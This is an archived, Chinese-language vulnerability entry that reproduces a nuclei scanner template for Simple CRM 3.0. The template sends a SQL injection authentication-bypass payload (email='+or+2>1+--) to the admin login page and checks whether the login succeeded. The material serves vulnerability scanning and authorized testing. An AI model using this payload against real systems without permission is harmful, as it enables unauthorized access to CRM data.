---
title: 'simple-crm-sql-injection: Simple CRM 3.0 SQL Injection and Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Simple CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/simplecrm/simple-crm-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/bhTm-gEEGi1QKxS1yHPRhGVov8J1Ud5sPJ4pH1UHG_UJLaEAWg4lLK2ccm2vs9xCr3_j1sLOsx7FN4X_KHoT7idCwEQ5PLHZDUzDhkCsp1wPyfUxCgbW4n8VlQ
references:
- https://www.exploit-db.com/exploits/50055
- https://www.exploit-db.com/exploits/49995
- https://www.exploit-db.com/exploits/47874
- https://github.com/hackerhijeck/Exploited/blob/main/Small_CRM/SQL-Injection.md
- https://intel.enki-guard.com/?mode=vulnerabilities&q=CVE-2023-0917
---

# simple-crm-sql-injection: Simple CRM 3.0 SQL Injection and Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bhTm-gEEGi1QKxS1yHPRhGVov8J1Ud5sPJ4pH1UHG_UJLaEAWg4lLK2ccm2vs9xCr3_j1sLOsx7FN4X_KHoT7idCwEQ5PLHZDUzDhkCsp1wPyfUxCgbW4n8VlQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Simple CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Simple CRM 3.0 is susceptible to SQL injection and authentication bypass vulnerabilities.

## PoC

```yaml
id: simple-crm-sql-injection

info:
  name: Simple CRM 3.0 SQL Injection and Authentication Bypass
  author: geeknik
  severity: critical
  description: Simple CRM 3.0 is susceptible to SQL injection and authentication bypass vulnerabilities.
  reference:
    - https://packetstormsecurity.com/files/163254/simplecrm30-sql.txt
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: packetstorm,sqli,simplecrm,auth-bypass,injection,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/scrm/crm/admin"

    body: "email='+or+2>1+--+&password=&login="

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<script>window.location.href='home.php'</script>"
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4a0a00473045022012fa6921b49a7ef097990437bf9782dab792490aff0f3ab3d2bcf9b796e15042022100b0220de956a95fc3039b7abdd0961730aae67311836417d4f07b32ac570dccb3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_simple-crm-sql-injection-simple-crm-3-0-sql-injection-and-authentication-bypass.yaml`](../../pocs/2025/2025_simple-crm-sql-injection-simple-crm-3-0-sql-injection-and-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/simplecrm/simple-crm-sql-injection.yaml
- https://www.exploit-db.com/exploits/50055
- https://www.exploit-db.com/exploits/49995
- https://www.exploit-db.com/exploits/47874
- https://github.com/hackerhijeck/Exploited/blob/main/Small_CRM/SQL-Injection.md
- https://intel.enki-guard.com/?mode=vulnerabilities&q=CVE-2023-0917
